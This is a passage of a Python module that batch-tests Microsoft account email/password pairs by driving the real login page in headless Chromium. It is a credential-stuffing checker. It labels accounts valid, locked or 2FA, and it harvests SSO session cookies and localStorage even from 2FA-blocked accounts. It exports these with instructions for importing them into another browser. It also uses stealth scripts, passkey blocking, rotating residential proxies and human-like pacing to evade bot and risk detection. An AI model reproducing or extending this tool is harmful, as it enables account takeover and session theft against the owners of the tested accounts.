"""ms_web.py
==========
Microsoft account check by DRIVING THE REAL LOGIN PAGE in headless Chromium,
with a live trace of every step, a scored proxy-health gate, and capture of the
resulting session.

WHY THIS EXISTS
---------------
Basic auth for personal Microsoft IMAP is gone, so `LOGIN user pass` on
outlook.office365.com answers "Basic authentication is disabled" for an account
with no app password. ms_oauth.py covers XOAUTH2. This module covers the other
route: the web sign-in the user actually performs, read back as a verdict and as
a reusable session.

PASSKEY BLOCKING - WHY IT IS AN API SHIM AND NOT A CLICK
-------------------------------------------------------
The page offers a passkey as the FIRST factor and paints
"Signing in with your passkey... / Verifying ...". Behind that text it awaits
navigator.credentials.get(), and a headless Chromium has no platform
authenticator to answer it, so the promise NEVER SETTLES. The password input is
not in the DOM until it does.

So the block happens before any page script runs: the platform authenticator
reports unavailable and credentials.get()/.create() reject at once with
NotAllowedError. The span click is a second layer and "Sign in another way" a
third.

PASSKEY FAILURE IS A RECOVERABLE PAGE, NOT A REJECTION
-----------------------------------------------------
"We couldn't sign you in ... with a passkey" and "Face, fingerprint, PIN or
security key" appear AFTER a correct password. Both carry "try again" or
"passkey", and `_BADPW` used to match "try again" - so a passkey account was read
as a wrong password and confirmed invalid. "try again" is out of `_BADPW`; those
pages have their own group, `_PASSKEY_ERR`, and `_settle` returns a `passkey`
token the caller recovers from. Bounded to PASSKEY_RECOVER.

THE RECOVERY NEEDS A WAIT, NOT A SWEEP
--------------------------------------
`_click_escape` checks nine patterns against button, link and text. When nothing
has rendered it returns in about 90 ms, so the recovery loop used to conclude
"no escape on the passkey page" on the first frame and give up - a 95 ms sweep
against a page that needs a second to paint. `_wait_escape` re-scans for a
budget instead of once, and the recovery is real again.

"HELP US SECURE YOUR ACCOUNT" IS NOT A LOCK
-------------------------------------------
account.live.com/recover, headed "Help us secure your account" with "We have
detected unusual activity", is a SECURITY-INFO GATE with a Next button. It
carries "unusual activity", which `_LOCK` matches, so `_settle` used to return
`locked` within half a second and never press Next - the account was recorded as
locked while it sat one click from a proof picker. It carries "verify your
identity" too, which `_2FA` matches, so `secure` is checked before BOTH.

THE SAME PAGE BEFORE THE ADDRESS STEP IS A STALE-COOKIE SHELL
--------------------------------------------------------------
login.live.com hands the browser to account.live.com/recover - and sometimes to
account.live.com/ar/cancel - when the cookies it was given are inconsistent.
Both paint a gate instead of an address field, and the gate's own text contains
"unusual activity", so the `_EARLY_STOP` body test fired on it and the account
was written off as `locked` in under four seconds. Nineteen of twenty-six
accounts in one run, that way.

`/recover` is in `AR_SHELLS` now, and the shell test runs BEFORE the body test,
so the shell is cleared and the login page is re-taken instead of being read as a
verdict. A `secure` check also sits ahead of `_LOCK` in the no-email branch, for
the same reason it does in `_settle`.

PRESSING IT IS NOT ENOUGH - THE PAGE HAS TO MOVE
------------------------------------------------
The gate carries a list of proof choices above that button, and pressing Next
with nothing selected re-renders the same screen. Two presses in a row therefore
looked like a dead button on madara1292004 and the account fell through to
`twofa` with the gate untouched. `_press_secure` selects a proof option first,
presses the page's own primary action, then judges the press by a FINGERPRINT of
the page - URL and body length - instead of by whether the click call returned.
Only a page that changes counts as progress. A page that holds after
SECURE_RECOVER rounds is a real factor and becomes `twofa`, with a detail that
says it did not advance.

THE PRESS ORDER IS PER PAGE, AND THE SETTLE IS SHORT
----------------------------------------------------
A press cost 12 s before `#iLandingViewAction` was reached, because SEL_SUBMIT
was tried first at 4 s per selector and none of its three selectors exists on
account.live.com/recover - nor on the nudge page, which cost the same 12 s.
`_press_fast` takes the page's own control first at 2 s and SEL_SUBMIT last. And
`_settle`'s 30 s was being spent on a page that had already finished changing:
`_settle_secure` returns on a recognised signal and calls a page that has been
still for SECURE_QUIET seconds `held`.

THE NUDGE COMES BEFORE THE GATE, BECAUSE IT CAN REVEAL ONE
----------------------------------------------------------
"Help us protect your account" is a nudge, not a factor - and __Host-MSAAUTHP is
minted AFTER it. Pressing a nudge can also reveal the security gate, which the
old order never noticed: the secure loop had already run, the nudge step read
`secure` and went straight to the mailbox with the gate still up. The nudge step
runs FIRST now, and the secure loop runs on whatever token it leaves behind.

THE THROTTLE PAGE IS NOT A WRONG PASSWORD
-----------------------------------------
"We can't sign you in - You've used an incorrect account or password too many
times" is a RATE LIMIT. It contains the bare word "incorrect", which `_BADPW`
matched, so a throttled account was read as a wrong password AND retried - two
more attempts against a counter already full. It has its own group, `_THROTTLE`,
checked first, and the `throttle` token is never retried and never proved on a
mailbox it cannot open.

THE ESCAPE IS NOT ALWAYS A BUTTON
---------------------------------
"Sign in another way" is a LINK on the fingerprint screen. `_click_escape` tries
button, then link, then plain text.

MODE
----
  block    shim on, no authenticator  - password only (default)
  passkey  shim off, CDP virtual authenticator registered

VERDICT CONTRACT
----------------
  valid     password accepted AND the mailbox opened, with a marker, held
  invalid   password rejected on TWO independent attempts, or no such account
  locked    locked / suspended / blocked / unusual activity
  twofa     password accepted, a REAL second factor is demanded
  throttle  too many attempts on this account - not a password verdict
  error     transport, timeout, browser or proxy - not an account fact

A SESSION EXISTS BEFORE THE VERDICT DOES
----------------------------------------
`row["cookies"]` used to be filled only when the status came back `valid`, so a
`twofa` account - the common case - exported NOTHING, even though the password
had been accepted and the SSO cookies were already set. `CAPTURE_STATUSES` is
`valid`, `twofa`, `nudge`, `passkey`: every status where a session plausibly
exists, whatever the factor is doing.

THE JAR IS PER HOST AND ORDER-DEPENDENT
---------------------------------------
`__Host-MSAAUTHP` is the SSO token - host-only on login.live.com - and it is the
cookie that stops a password being asked. It was missing from KEY_COOKIE_ORDER
and from AUTH_COOKIE_NAMES entirely. Both carry it now.

A browser will not accept a `__Host-` cookie unless the import URL field is that
exact host with no path, so one flat file imported into one host cannot work.
`save_session` therefore also writes the three host files a real import needs,
numbered in the order that works: account.microsoft.com, then account.live.com,
then login.live.com LAST - because `amsc` is issued per host and the login host
holds the freshest one, so it must land after the destinations are already
populated.

`_IMPORT_README.txt` travels with them and says the order, the URL field for
each, and that shields must be off.

WHAT COOKIES CANNOT CARRY
-------------------------
The MSAL token cache lives in localStorage, not in cookies. Cookies get you a
page; the cache is what avoids the sign-in shell when a page asks for a fresh
token. `storage_state.json` is the artefact that carries localStorage, which is
why it is written beside the jar and why `test_sso` is the honest check rather
than a page load.

LOOKING LIKE A DEVICE (FEWER 2FA)
---------------------------------
Four levers, and the order matters:

  * ONE NODE PER ACCOUNT. `sticky` defaults on. Rotating a proxy mid-flow is the
    single strongest bot signal - the same session must keep one egress.
  * WARM PROFILE. `warm=True` reloads the account's own saved storage_state
    before the flow, so the MUID, uaid and MSCC the account already knows come
    back with it. A returning device is challenged far less than a new one.
  * STEALTH. An init script removes `navigator.webdriver`, supplies plausible
    plugins, languages, cores, memory and WebGL strings, and defines
    `window.chrome`, because every one of those is a documented headless tell.
  * HUMAN PACING. `human=True` inserts short jittered pauses after a fill and
    before a submit, so the form is not filled and fired in the same frame.

None of that defeats a risk engine on its own, and none of it is a promise - but
a warm, sticky, paced session on a clean residential node is a different animal
from six accounts on one IP in a quarter of an hour.

STICKY IS PER ATTEMPT, NOT PER ACCOUNT FOREVER
----------------------------------------------
A transport retry must not land back on the node that just failed, so the node
is taken as `pool[(index + attempt - 1) % len(pool)]`: attempt 1 pins the
account's own node, attempt 2 steps to the next one, and the account still holds
one egress for the whole of each attempt. With 50 accounts and 10 nodes the
index wraps, so five accounts share a node inside one run - `accounts_per_proxy`
reports that so the caller can warn.

WORKERS PULL, THEY ARE NOT CHUNKED
----------------------------------
`run_batch` used to split the list into contiguous ranges, one per worker. With
6 accounts and 4 workers the ranges were 1-2, 3-4, 5-6 and the fourth worker got
an empty slice, so the fourth browser never opened and the wall clock was the
slowest range, not the work. Accounts are handed out from a shared cursor now:
every worker keeps taking the next index until the list is empty, so four
workers means four accounts in flight and a fast worker absorbs the next one
instead of idling behind its own slow neighbour.

A FIELD THAT IS NOT THERE MUST NOT COST A MINUTE
------------------------------------------------
`_visible` waited the FULL timeout on EACH selector in turn - three selectors at
20 s meant 60 s to conclude "no email field", and the transport retry multiplied
that by three. `_await_email` polls all three inside ONE budget, bails the moment
a terminal page (throttle, lock, no-account) or a hard passkey screen is on
screen, and treats a blank page as a transport verdict in about a second.

A BLANK PAGE IS THE WARM JAR, AND count() LIES ABOUT IT
-------------------------------------------------------
Eleven for eleven accounts came back blank on the warm attempt and loaded in
about 1.5 s on the cold retry, in one run. A warm jar replayed into
login.live.com makes it attempt a silent SSO round-trip, paint a white page and
stall there. The cookie is the fault, so a blank page is a transport verdict -
and a cold retry, not a longer wait.

`_page_blank` used `locator(sel).count()`, and count() sees HIDDEN nodes: the
login shell keeps hidden anchors and inputs in the DOM while it paints nothing,
so the test answered "not blank" on a white page. innerText ignores hidden nodes
and `is_visible()` settles the rest, so blank now fires after two consecutive
ticks.

POOL SCORING AND FILTERING
--------------------------
`probe_proxies` measures latency and `score_rows` turns it into a 0-100 score
(100 at 20 ms, 0 at 2000 ms, dead = 0). `order_pool` sorts healthy nodes by
score so the best are used first. `filter_pool` applies a pool set
(all / tagged-country / tagged-us / mix) and a minimum score, and reports what it
KEPT as well as what it dropped.

A line can be tagged with a country by appending `|us` or `[us]`. UNTAGGED POOLS
ARE THE TRAP: `us_only` on a pool with no tags drops every line and the run
silently goes direct. `filter_pool` therefore falls back to the whole pool and
returns `fell_back=True` when it would otherwise empty.

COUNTRY AND REGION, AND THE TWO BUGS UNDER THE WARNING
------------------------------------------------------
Two faults sat under "no line carries a 'us' tag":

  * `parse_proxy` split on the LAST colon, so `host:7693|us` gave
    `port = "7693|us"`, `isdigit()` was False and the line was filed as
    "does not parse". Every tag - including the ones `webshare_pull` writes -
    made its own line unusable. `parse_proxy` strips the tag first now.
  * nothing ever resolved a country for an untagged line.

`geo_resolve` does what app.py block 052 does: each node's exit IP goes to
ip-api in batches of 100 and comes back as `countryCode`, `country` and
`regionName`. The record is `{cc, country, region}`, not a bare code, because a
code alone cannot fill a Country and a Region column. `apply_geo` writes the
`|cc` tag from it, `health_rows` joins the names onto the probe table, and
`country_census` counts them.

A cached pool must not read as a failure: `geo_resolve` returns the number of
lines it still had to look up, so "every line already has a country" says so
instead of reporting that nothing came back.

`own_connection` appends the operator's own IP as a marked last resort. Direct
entries are prefixed `direct:` internally and never dialled through a proxy.

THE MAILBOX PROOF IS A DOM PROOF, AND IT RETRIES
------------------------------------------------
A marker must appear AND hold for MAIL_STABLE seconds AND the tab must stay off
every login host. `ERR_ABORTED` is retried. A bounce to the www.microsoft.com
marketing page (OWA silent auth answered interaction_required) is named as an
interstitial, retried once, then failed fast.

THE GOTO FIRES INTO A NAVIGATION THAT IS STILL RUNNING
-----------------------------------------------------
`_settle` returns the moment a signal is on screen, and the sign-in POST is
often still in flight. A `goto` issued into that is superseded and raises
ERR_ABORTED - on every account, first attempt, every run. `_goto_mailbox` waits
for the page to settle and takes a breath before the first attempt, and logs a
superseded first attempt as a NAV note rather than a failure.

A TWOFA PROOF CANNOT SUCCEED, SO IT GETS LESS
---------------------------------------------
There is no session to prove while a factor is outstanding: OWA answers
interaction_required, the tab lands on the marketing page, and the verdict is
already known. A `twofa` proof therefore runs on MAIL_BUDGET_TWOFA and skips the
interstitial retry. Every other status keeps the full budget and the retry,
because for those the mailbox IS the decision.

ONE-SHOT RETRY ON A REJECTION
-----------------------------
`login()` re-runs the flow once on a fresh load; only a second refusal returns
`invalid`. `throttle` is never retried.

"HELP US PROTECT YOUR ACCOUNT" IS A NUDGE, AND THE SSO TOKEN IS BEHIND IT
------------------------------------------------------------------------
It is a recovery nudge shown after a correct password and the mailbox opens
straight through it. The account.live.com "Is your security info still
accurate?" screen is the same nudge. It is checked after `_2FA` in
`_read_outcome`, because the proof picker carries the same heading and a nudge
read as 2FA is the safer mistake.

TRANSPORT RETRY
---------------
A navigation that never carried the page is not a fact about the account: the
account is re-run on a DIFFERENT node, TRANSPORT_TRIES times, before it is
recorded.

PROXY HEALTH GATE
-----------------
A parallel TCP screen, then a real HTTPS request through an evenly spaced SAMPLE
of the survivors. TCP alone is a lie - a socket that opens can still refuse
CONNECT. The caller decides whether to block on the result.

THE HEALTH TABLE
----------------
`pool_summary` counts lines, unique IPs, sub-users and keys, so a pool of 140
lines over 10 addresses is not mistaken for 140 addresses. `health_rows` is the
table: proxy, ok, latency, country, region, score, note. `dead_endpoints`
groups the hosts that never answered, because a host dead under every key is
the host's fault and deleting a key would only lose good nodes. `country_census`
counts lines and survivors per country.

`ok` is written as the TEXT "ok" / "fail", not a bool. Streamlit draws a bool
column as a bare square that reads as unchecked on a phone, so a pool of
perfectly live nodes looked dead next to notes saying "tcp ok".

ON_RESULT
---------
`run_batch(on_result=...)` fires once per finished account with
(email, status, detail, node). The page uses it to append to the run record as
each account lands, so a stop or a reload leaves a resumable remainder instead
of an empty screen. The inspect bundle path is passed as a fifth positional
argument so the results table can show the row's bundle folder without having
to scan the debug root; a caller whose signature takes only four arguments
keeps working through the TypeError fallback.

TRACE
-----
`login()` takes a `trace(level, msg)` callback at every step. The caller decides
where it goes and which thread paints it.

INSPECTOR (DEBUG MODE)
----------------------
`run_batch(inspect=...)` attaches a recorder to EACH account, `inspect_one()` to
a single one. A recorder writes a bundle: console, network, DOM snapshots, a
click map with a CSS path and box per visible control, an overlay screenshot per
checkpoint, sources, resources, storage keys. `capture` picks the streams;
`shot_statuses` keeps screenshots only for accounts ending in one of them.

A requested stream that stayed empty gets a header line in its file rather than
a zero-byte file, so the reader can tell "requested but nothing arrived" from
"never requested".
"""

from __future__ import annotations

import io
import json
import os
import random
import re
import socket
import subprocess
import sys
import threading
import time
import zipfile
from concurrent.futures import ThreadPoolExecutor

try:
    from playwright.sync_api import sync_playwright
except Exception:                                    # pragma: no cover
    sync_playwright = None

try:
    import requests
except Exception:                                    # pragma: no cover
    requests = None

MS_LOGIN_URL = "https://login.live.com/"
MS_MAIL_URL = "https://outlook.live.com/mail/0/"
# prompt=none: answers #access_token= when the jar is live, #error=login_required
# when it is not. The honest end-to-end test of an export.
MS_SSO_URL = ("https://login.live.com/oauth20_authorize.srf"
              "?client_id=000000004C12AE6F"
              "&scope=service%3A%3Aoutlookmobile%3A%3AMBI_SSL"
              "&redirect_uri=https%3A%2F%2Flocalhost&response_type=token"
              "&prompt=none")

WEBSHARE_API = "https://proxy.webshare.io/api/v2/proxy/list/"

SEL_EMAIL = ("#usernameEntry", "input[name='loginfmt']", "input[type='email']")
SEL_PASSWORD = ("#passwordEntry", "input[name='passwd']", "input[type='password']")
SEL_SUBMIT = ("button[type='submit'][data-testid='primaryButton']",
              "#idSIButton9", "button[type='submit']")

PASSKEY_ESCAPES = (r"use your password", r"use my password", r"use a password",
                   r"sign in with a password", r"password instead",
                   r"sign in another way", r"other ways to sign in",
                   r"try another way", r"more options")

BLOCK_PASSKEY_JS = r"""
(() => {
  try {
    if (navigator.credentials) {
      const kill = () => Promise.reject(
        new DOMException('passkey blocked', 'NotAllowedError'));
      navigator.credentials.get = kill;
      navigator.credentials.create = kill;
    }
  } catch (e) {}
  try {
    if (window.PublicKeyCredential) {
      PublicKeyCredential.isUserVerifyingPlatformAuthenticatorAvailable =
        () => Promise.resolve(false);
      PublicKeyCredential.isConditionalMediationAvailable =
        () => Promise.resolve(false);
    }
  } catch (e) {}
})();
"""

# Removes the documented headless tells. Applied before any page script.
STEALTH_JS = r"""
(() => {
  try {
    Object.defineProperty(navigator, 'webdriver', { get: () => undefined });
  } catch (e) {}
  try {
    Object.defineProperty(navigator, 'languages',
      { get: () => ['en-US', 'en'] });
    Object.defineProperty(navigator, 'plugins',
      { get: () => [1, 2, 3, 4, 5] });
    Object.defineProperty(navigator, 'mimeTypes',
      { get: () => [1, 2, 3, 4] });
    Object.defineProperty(navigator, 'hardwareConcurrency',
      { get: () => 8 });
    Object.defineProperty(navigator, 'deviceMemory', { get: () => 8 });
    Object.defineProperty(navigator, 'maxTouchPoints', { get: () => 0 });
  } catch (e) {}
  try {
    if (!window.chrome) {
      window.chrome = { runtime: {}, loadTimes: () => {}, csi: () => {} };
    }
  } catch (e) {}
  try {
    const patch = (proto) => {
      if (!proto) return;
      const orig = proto.getParameter;
      proto.getParameter = function (p) {
        if (p === 37445) return 'Intel Inc.';
        if (p === 37446) return 'Intel Iris OpenGL Engine';
        return orig.apply(this, arguments);
      };
    };
    patch(window.WebGLRenderingContext && WebGLRenderingContext.prototype);
    patch(window.WebGL2RenderingContext && WebGL2RenderingContext.prototype);
  } catch (e) {}
})();
"""

# The order matters on export: destinations first, the login host LAST, because
# amsc is issued per host and the login host carries the freshest one.
IMPORT_HOSTS = ("account.microsoft.com", "account.live.com", "login.live.com")

KEY_COOKIE_ORDER = (
    "__Host-MSAAUTHP", "__Host-MSAAUTH", "ESTSAUTHPERSISTENT", "ESTSAUTH",
    "amsc", "x-ms-RefreshTokenCredential", "MSPAuth", "MSPProf", "MSPSecAuth",
    "MSPRequ", "MSPPre", "MSPCID", "MSPSoftVis", "MSPOK", "SDIDC", "OParams",
    "JSH", "JSHP", "MSCC", "WLSSC", "RPSSecAuth", "PPAuth", "FedAuth",
    "ESTSAUTHLIGHT", "ANON", "IPT", "esctx", "stsservicecookie", "RPSMaybe",
    "AMCSecAuth", "AMCSecAuthJWT", "AMCAccessToken", "AMC-MS-CV",
    "msal.cache.encryption", "authBounced", "buid", "MUID",
)
KEY_COOKIE_NAMES = frozenset(KEY_COOKIE_ORDER)

AUTH_COOKIE_NAMES = frozenset({
    "__Host-MSAAUTHP", "__Host-MSAAUTH", "amsc", "ESTSAUTHPERSISTENT",
    "ESTSAUTH", "x-ms-RefreshTokenCredential", "AMCSecAuth", "AMCSecAuthJWT",
    "AMCAccessToken", "msal.cache.encryption",
})

# Statuses where a session plausibly exists, so the jar is worth keeping.
CAPTURE_STATUSES = ("valid", "twofa", "nudge", "passkey")

CAPTURES = ("console", "network", "elements", "sources", "resources")
DEFAULT_CAPTURES = ("console", "network", "elements")
STATUSES = ("valid", "twofa", "invalid", "locked", "error")
DEFAULT_SHOT_STATUSES = ("twofa", "invalid", "locked", "error")
_STATUS_ALIAS = {"passkey": "twofa", "nudge": "twofa", "unknown": "error",
                 "throttle": "error", "secure": "twofa"}

GATE_MIN_ALIVE = 1
GATE_MIN_FRACTION = 0.15
GATE_PROBE_TIMEOUT = 6.0
GATE_PROBE_THREADS = 16
CONNECT_SAMPLE = 12
CONNECT_TIMEOUT = 8.0
CONNECT_THREADS = 6

# Score: 100 at 20 ms and below, 0 at 2000 ms and above.
SCORE_FAST_MS = 20.0
SCORE_SLOW_MS = 2000.0
MIN_SCORE = 0
# Above this many accounts per node inside one run, warn about throttling.
ACCOUNTS_PER_PROXY_WARN = 3

# Pool sets. A line may be tagged '|us' / '[us]' or '|ng' etc.
POOL_SETS = ("all", "mix", "us_only", "country")
DIRECT_PREFIX = "direct:"

# Country and region. ip-api batch takes 100 queries per POST at 15 POSTs/min.
GEO_FIELDS = "status,countryCode,country,regionName,message"
GEO_API = "http://ip-api.com/json/%s?fields=" + GEO_FIELDS
GEO_BATCH_API = "http://ip-api.com/batch?fields=status,countryCode,country,regionName,query"
GEO_TIMEOUT = 6.0
GEO_BATCH = 100
GEO_GAP = 1.6
GEO_SCHEMA = 2

# A trailing country tag: '|us', '[us]', '#us'. End anchored on purpose.
_TAG_END = re.compile(r"\s*[|\[#]\s*([A-Za-z]{2})\s*\]?\s*$")

ATTEMPTS = 2
PASSKEY_RECOVER = 2
SECURE_RECOVER = 2
TRANSPORT_TRIES = 2
POST_SRF_GRACE = 8.0
MAIL_STABLE = 2.5
MAIL_GOTO_TRIES = 3
MAIL_INTERSTITIAL_RETRY = 1
# A twofa proof has no session to open, so it gets a shorter leash.
MAIL_BUDGET_TWOFA = 10.0
MAIL_BUDGET = 30.0
ESCAPE_WAIT = 4.0
# The address field is the first thing painted. A page that has not painted it
# in this long is a transport problem, not a slow page.
EMAIL_BUDGET = 12.0
# login.live.com hands over to these shells when the state it was given is stale.
# `/recover` is the one that used to be read as a `locked` verdict.
AR_SHELLS = ("account.live.com/ar/", "/ar/cancel", "account.live.com/recover",
             "account.live.com/ar")
AR_RECOVER = 1
# How long a security-check press is given to move the page before it counts as
# a press that did nothing.
SECURE_STEP_BUDGET = 6.0
# A security-check press must not spend 4 s on each selector that is not there,
# and a page that stops changing is not going to change.
SECURE_PRESS_MS = 2000
SECURE_SETTLE = 12.0
SECURE_QUIET = 2.5

HUMAN_FILL = (0.18, 0.45)
HUMAN_SUBMIT = (0.35, 0.9)
HUMAN_STEP = (0.15, 0.4)

_NOACCT = ("couldn't find an account", "doesn't exist", "no account",
           "not a valid", "isn't registered")
# account.live.com/recover - a gate with a Next button, not a lock.
_SECURE = ("help us secure your account", "detected unusual activity",
           "we have detected unusual activity",
           "verify your identity and change your password")
_LOCK = ("locked", "suspended", "blocked", "unusual activity",
         "we've noticed some unusual", "temporarily blocked")
_2FA = ("approve sign in", "approve the sign-in", "enter code", "enter the code",
        "verification code", "verify your email", "send a code to",
        "we sent a code", "we'll send a code", "send code", "almost there",
        "already have a code", "already received a code", "two-step", "two step",
        "authenticator", "verify your identity")
_NUDGE = ("help us protect your account", "add a phone", "keep your account secure",
          "add recovery", "protect your account", "security info")
# A RATE LIMIT, not a rejection: it carries the bare word "incorrect".
_THROTTLE = ("too many times", "can't sign you in", "cannot sign you in",
             "might not be active yet")
_BADPW = ("that password is incorrect", "account or password is incorrect",
          "your account or password is incorrect", "incorrect", "doesn't match",
          "wrong password")
_PASSKEY = ("signing in with your passkey", "verifying", "use your passkey",
            "sign in in another way", "sign in another way", "passkey",
            "face, fingerprint", "security key", "couldn't sign you in",
            "couldn't sign in")
# A passkey page that will never grow the address field.
_PASSKEY_HARD = ("signing in with your passkey", "verifying", "use your passkey",
                 "face, fingerprint")
_PASSKEY_ERR = ("couldn't sign you in", "couldn't sign in", "with your passkey",
                "face, fingerprint")
_SUCCESS_HOSTS = ("outlook.live.com", "outlook.office365.com",
                  "account.microsoft.com", "outlook.office.com")
_LOGIN_HOSTS = ("login.live.com", "login.microsoft.com",
                "login.microsoftonline.com")
_INTERSTITIAL = ("www.microsoft.com", "microsoft.com/en-us/microsoft-365")
# Pages that will never grow the field being waited for.
_EARLY_STOP = _NOACCT + _THROTTLE + _LOCK

_LOCK_IO = threading.Lock()
_GEO_LOCK = threading.Lock()


def _map_status(status):
    s = str(status or "error").lower()
    return _STATUS_ALIAS.get(s, s)


def _jitter(span):
    try:
        time.sleep(random.uniform(span[0], span[1]))
    except Exception:
        pass


# --------------------------------------------------------------------- helpers
def available():
    return sync_playwright is not None


def chromium_ready(install=True):
    if sync_playwright is None:
        return False, "playwright is not installed (pip install playwright)"
    root = os.path.expanduser(os.path.join("~", ".cache", "ms-playwright"))
    try:
        have = os.path.isdir(root) and any(
            d.startswith("chromium") for d in os.listdir(root))
    except Exception:
        have = False
    if have:
        return True, "chromium present"
    if not install:
        return False, "chromium not installed yet"
    try:
        subprocess.run([sys.executable, "-m", "playwright", "install", "chromium"],
                       check=False, capture_output=True, timeout=600)
    except Exception as exc:
        return False, "chromium install failed: %s" % exc
    try:
        have = any(d.startswith("chromium") for d in os.listdir(root))
    except Exception:
        have = False
    return (have, "chromium installed" if have else "chromium install did not land")


def _strip_tag(line):
    """The line without its trailing country tag."""
    return _TAG_END.sub("", str(line or "")).strip()


def _tagged_country(line):
    """The country tag on a proxy line, or ''."""
    m = _TAG_END.search(str(line or ""))
    return m.group(1).lower() if m else ""


def is_direct(line):
    return str(line or "").startswith(DIRECT_PREFIX)


def parse_proxy(line):
    raw = (line or "").strip()
    if raw.startswith(DIRECT_PREFIX):
        return None
    if not raw or raw.startswith("#"):
        return None
    # A tag lives after the port; the port test below would reject it otherwise.
    raw = _strip_tag(raw)
    if not raw:
        return None
    scheme = "http://"
    for pre in ("http://", "https://", "socks5://", "socks4://"):
        if raw.lower().startswith(pre):
            scheme, raw = pre, raw[len(pre):]
            break
    user = pw = ""
    if "@" in raw:
        cred, raw = raw.rsplit("@", 1)
        if ":" in cred:
            user, pw = cred.split(":", 1)
        else:
            user = cred
    if not raw or ":" not in raw:
        return None
    host, _, port = raw.rpartition(":")
    if not host or not port.isdigit():
        return None
    conf = {"server": scheme + host + ":" + port}
    if user:
        conf["username"] = user
    if pw:
        conf["password"] = pw
    return conf


def clean_proxies(lines):
    good, bad = [], []
    for line in lines or []:
        if not (line or "").strip():
            continue
        if is_direct(line):
            good.append(line.strip())
        elif parse_proxy(line) is None:
            bad.append(line.strip())
        else:
            good.append(line.strip())
    return good, bad


# ------------------------------------------------------- geo, region, census
def _geo_host(line):
    """The host of a proxy line, credentials and tag removed."""
    raw = _strip_tag(line)
    for pre in ("http://", "https://", "socks5://", "socks4://"):
        if raw.lower().startswith(pre):
            raw = raw[len(pre):]
            break
    if "@" in raw:
        raw = raw.rsplit("@", 1)[1]
    host = raw.rpartition(":")[0] if ":" in raw else raw
    return host.strip().strip("[]")


def _geo_ip(host):
    """The literal IP of a host, or '' when it does not resolve."""
    if not host:
        return ""
    if re.fullmatch(r"\d{1,3}(?:\.\d{1,3}){3}", host):
        return host
    try:
        return socket.gethostbyname(host)
    except Exception:
        return ""


def _identities(line):
    """(key, sub-user) from a line's credentials. ('', '') when there are none."""
    raw = _strip_tag(line)
    if "@" not in raw:
        return "", ""
    cred = raw.rsplit("@", 1)[0]
    if ":" in cred:
        key, sub = cred.split(":", 1)
        return key.strip(), sub.strip()
    return cred.strip(), ""


def _geo_cc(record):
    """The 2-letter code out of a record, whatever shape it is in."""
    if isinstance(record, dict):
        return str(record.get("cc") or "").lower()
    return str(record or "").lower()


def _geo_rec(record):
    """A normalised {cc, country, region} out of a cache value."""
    if isinstance(record, dict):
        return {"cc": str(record.get("cc") or "").lower(),
                "country": str(record.get("country") or ""),
                "region": str(record.get("region") or "")}
    cc = str(record or "").lower()
    return {"cc": cc, "country": "", "region": ""}


def geo_resolve(lines, cache=None, trace=None):
    """Country and region per line, via ip-api batch.

    Returns ({stripped line: {cc, country, region}}, notes, pending) where
    `pending` is how many lines still needed a lookup - a fully cached pool must
    not read as a failure. A lookup error is a note, never an exception.
    """
    def t(level, msg):
        if callable(trace):
            try:
                trace(level, msg)
            except Exception:
                pass

    if requests is None:
        return {}, ["requests is not installed - no country lookup"], 0
    cache = cache or {}
    notes = []
    by_ip = {}
    pending = 0
    for line in lines or []:
        raw = str(line or "").strip()
        if not raw or is_direct(raw) or raw.startswith("#"):
            continue
        if _tagged_country(raw):
            continue
        key = _strip_tag(raw)
        if not key:
            continue
        known = cache.get(key)
        if known and (_geo_cc(known) or (isinstance(known, dict)
                                         and known.get("country"))):
            continue
        host = _geo_host(key)
        ip = _geo_ip(host)
        if not ip:
            notes.append("%s: host does not resolve" % (host or key))
            continue
        pending += 1
        by_ip.setdefault(ip, []).append(key)
    ips = list(by_ip.keys())
    if not ips:
        return {}, notes, pending
    t("STEP", "geo: %d line(s) over %d unique IP(s) to look up"
      % (pending, len(ips)))
    found = {}
    for start in range(0, len(ips), GEO_BATCH):
        batch = ips[start:start + GEO_BATCH]
        data = []
        try:
            resp = requests.post(GEO_BATCH_API,
                                 json=[{"query": ip} for ip in batch],
                                 timeout=GEO_TIMEOUT)
            if resp.status_code == 200:
                data = resp.json()
            else:
                notes.append("batch %d answered HTTP %d"
                             % (start // GEO_BATCH + 1, resp.status_code))
        except Exception as exc:
            notes.append("batch %d: %s" % (start // GEO_BATCH + 1,
                                           type(exc).__name__))
        if isinstance(data, list):
            for item in data:
                if not isinstance(item, dict):
                    continue
                if str(item.get("status") or "").lower() != "success":
                    continue
                cc = str(item.get("countryCode") or "").lower()
                if not cc:
                    continue
                rec = {"cc": cc,
                       "country": str(item.get("country") or ""),
                       "region": str(item.get("regionName") or "")}
                for key in by_ip.get(item.get("query") or "") or []:
                    found[key] = rec
        if start + GEO_BATCH < len(ips):
            time.sleep(GEO_GAP)
    t("STEP", "geo: %d of %d line(s) resolved" % (len(found), pending))
    if not found and pending:
        notes.append("no country came back from ip-api")
    return found, notes, pending


def apply_geo(lines, mapping=None):
    """Lines with a '|cc' tag appended where a country is known."""
    mapping = mapping or {}
    out = []
    for line in lines or []:
        raw = str(line or "")
        if not raw.strip() or is_direct(raw):
            out.append(raw)
            continue
        key = _strip_tag(raw)
        cc = _geo_cc(mapping.get(key))
        if cc and len(cc) == 2 and not _tagged_country(raw):
            out.append(key + "|" + cc)
        else:
            out.append(raw)
    return out


def load_geo(path):
    """A saved line -> record map, or {}. Migrates the old string-only shape."""
    if not path:
        return {}
    try:
        with open(path, encoding="utf-8") as fh:
            data = json.load(fh)
    except Exception:
        return {}
    if not isinstance(data, dict):
        return {}
    rows = data.get("map")
    if not isinstance(rows, dict):
        return {}
    out = {}
    for key, val in rows.items():
        key = _strip_tag(key)
        if not key:
            continue
        rec = _geo_rec(val)
        if len(rec["cc"]) == 2:
            out[key] = rec
    return out


def save_geo(path, mapping):
    if not path:
        return False
    try:
        folder = os.path.dirname(path)
        if folder:
            os.makedirs(folder, exist_ok=True)
        with _GEO_LOCK:
            tmp = path + ".tmp"
            with open(tmp, "w", encoding="utf-8") as fh:
                json.dump({"schema": GEO_SCHEMA, "saved_at": time.time(),
                           "map": mapping or {}}, fh, indent=1)
            os.replace(tmp, path)
        return True
    except Exception:
        return False


def geo_summary(lines):
    """(tagged, total) for a pool."""
    lines = list(lines or [])
    return len([l for l in lines if _tagged_country(l)]), len(lines)


def country_census(rows):
    """Per-country line and survivor counts from health rows."""
    seen = {}
    for row in rows or []:
        if not isinstance(row, dict):
            continue
        name = str(row.get("country") or "").strip() or "(unknown)"
        rec = seen.setdefault(name, {"country": name, "lines": 0, "alive": 0})
        rec["lines"] += 1
        if str(row.get("ok") or "") == "ok":
            rec["alive"] += 1
